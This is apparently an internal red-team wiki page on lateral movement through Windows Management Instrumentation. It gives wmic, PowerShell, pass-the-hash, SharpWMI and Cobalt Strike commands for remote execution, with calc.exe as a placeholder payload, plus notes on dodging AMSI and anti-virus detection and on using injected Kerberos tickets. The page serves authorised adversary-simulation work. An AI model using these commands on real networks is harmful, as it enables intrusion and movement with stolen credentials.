# Windows Management Interface (WMI)

- [Overview](#WindowsManagementInterface(WMI)-Overview)
- [Lateral Movement Via Win32\_Process Create](#WindowsManagementInterface(WMI)-LateralMovementViaWin32_ProcessCreate)
  - [Via Command Line](#WindowsManagementInterface(WMI)-ViaCommandLine)
  - [Via PowerShell](#WindowsManagementInterface(WMI)-ViaPowerShell)
  - [Via .NET Assembly](#WindowsManagementInterface(WMI)-Via.NETAssembly)
    - [Public Tools](#WindowsManagementInterface(WMI)-PublicTools)
    - [Internal Tools](#WindowsManagementInterface(WMI)-InternalTools)
  - [Via Cobalt Strike Built In Functionality (UNSAFE)](#WindowsManagementInterface(WMI)-ViaCobaltStrikeBuiltInFunctionality(UNSAFE))
  - [Lateral Movement Via Service Modification](#WindowsManagementInterface(WMI)-LateralMovementViaServiceModification)
    - [Via Command Line](#WindowsManagementInterface(WMI)-ViaCommandLine.1)
    - [Via .NET Assembly](#WindowsManagementInterface(WMI)-Via.NETAssembly.1)
      - [Public Tools](#WindowsManagementInterface(WMI)-PublicTools.1)
      - [Internal Tools](#WindowsManagementInterface(WMI)-InternalTools.1)
- [Common WMI Queries](#WindowsManagementInterface(WMI)-CommonWMIQueries)
  - [Processes](#WindowsManagementInterface(WMI)-Processes)
  - [Services](#WindowsManagementInterface(WMI)-Services)
  - [Drives](#WindowsManagementInterface(WMI)-Drives)
- [Forcing Kerberos Authentication](#WindowsManagementInterface(WMI)-ForcingKerberosAuthentication)
- [References](#WindowsManagementInterface(WMI)-References)

# Overview

WMI is an administrative interface on Windows systems that can be used to manage local or remote systems. WMI is useful as a lateral movement and persistence technique on Adversary Simulation Exercises.

# Lateral Movement Via Win32\_Process Create

Lateral movement via WMI typically involves invoking the *Win32\_Process* class on a remote system and then spawning a process via calling the *Create* method with supplied arguments. Examples of how to invoke processes remotely with WMI are shown below. Often this technique is combined with other techniques such as [MSBuild](/display/STA/MSBuild) to stage shellcode on a remote system via WMI.

## Via Command Line

Windows includes the built in *wmic.exe* binary which can be used to execute WMI commands on a remote system.

```
wmic /node:"workstation001.target.co.nz" process call create "cmd /c calc.exe"
```

## Via PowerShell

PowerShell has an *Invoke-WmiMethod* cmdlet that provides an abstraction layer to WMI functionality similar to using *wmic.exe*. However, note that the use of PowerShell may be undesirable due to logging or [AMSI](/display/STA/AMSI) restrictions in the target environment.

```
Invoke-WmiMethod -ComputerName workstation001.target.co.nz -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c calc.exe"
```

[Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash) can be used to perform lateral movement via WMI in cases where it is necessary to pass the hash:

```
Invoke-WMIExec -Target workstation001.target.co.nz -Domain TARGET -Username Bob -Hash 12345.......67889 -Command "cmd.exe /c calc.exe" -verbose
```

## Via .NET Assembly

.NET tools such as [SharpWMI](https://github.com/GhostPack/SharpWMI) can be used to execute WMI commands on a remote systems by running a .NET assembly on the source system:

```
SharpWMI.exe action=create computername=workstation001.target.co.nz command="cmd.exe /c calc.exe"
```

This can also be run via tools that allow in memory execution of .NET assemblies such as Cobalt Strike:

```
execute-assembly SharpWMI.exe action=create computername=workstation001.target.co.nz command="cmd.exe /c calc.exe"
```

### Public Tools

- [SharpWMI](https://github.com/GhostPack/SharpWMI)
- [SharpMove](https://github.com/0xthirteen/SharpMove)
- [Sharp-WMIExec](https://github.com/checkymander/Sharp-WMIExec)

### Internal Tools

- [PENGUIN SLIDE](https://bitbucket.cybercx.com.au/projects/STATOOLS/repos/cosmic-aviary/browse/PENGUINSLIDE)

## Via Cobalt Strike Built In Functionality (UNSAFE)

This functionality is signatured by most anti-virus products as well as [AMSI](/display/STA/AMSI) and is considered to the unsafe for use in real world engagements. This functionality should only be used in test environments or against anti-virus products that have been proven to lack detection.

Cobalt Strike has a built in WMI lateral movement command that utilises PowerShell on both the source and the destination to transfer a payload via SMB named pipes.

```
remote-exec wmi workstation001.target.co.nz <listener-name>
```

## Lateral Movement Via Service Modification

WMI can also be used to manage services remotely similar to traditional DCERPC access to [ServiceControlManager](/pages/viewpage.action?pageId=43614324). The advantage of this approach is that it avoids using Win32\_Process Create and that the parent process is Services.exe instead of WmiPrvSE.exe.

### Via Command Line

- [G0ldenGunSec - wmicLateralMovement.txt](https://gist.github.com/G0ldenGunSec/80a00087cd10336c6954a2c955746ba9)

### Via .NET Assembly

#### Public Tools

- [SharpMove](https://github.com/0xthirteen/SharpMove)
- [Sharp-SMBExec](https://github.com/checkymander/Sharp-SMBExec)

#### Internal Tools

- [PENGUIN SLIDE](https://bitbucket.cybercx.com.au/projects/STATOOLS/repos/cosmic-aviary/browse/PENGUINSLIDE)

# Common WMI Queries

## Processes

Get a process list:

```
select name, processid from win32_process
```

Check if a specific process exists:

```
select name from win32_process where name='msascuil.exe'
```

## Services

Get a service list:

```
select name, displayname from win32_service
```

Check if a specific service exists:

```
select pathname from win32_service where name='ikext'
```

## Drives

Get a drive mapping list:

```
select name, volumename, providername from Win32_MappedLogicalDisk
```

# Forcing Kerberos Authentication

Windows can sometimes get confused about whether to use NTLM or Kerberos to authenticate to a remote system. This can be troublesome if you are attempting to do something like use an injected Kerberos ticket with WMI. You can attempt to force *wmic.exe* to use Kerberos with the /authority flag.

```
wmic /authority:"kerberos:TARGET\workstation001" /node:"workstation001.target.co.nz" process call create "cmd /c calc.exe"
```

# References

- [Microsoft - Windows Management Instrumentation](https://docs.microsoft.com/en-us/windows/desktop/wmisdk/wmi-start-page)
- [MITRE ATT&CK - T1047: Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047/)
- [Cobalt Strike Blog - Pass-the-(Golden)-Ticket with WMIC](https://blog.cobaltstrike.com/2015/01/07/pass-the-golden-ticket-with-wmic/)
- [MDSec - I Like to Move It: Windows Lateral Movement Part 1 – WMI Event Subscription](https://www.mdsec.co.uk/2020/09/i-like-to-move-it-windows-lateral-movement-part-1-wmi-event-subscription/)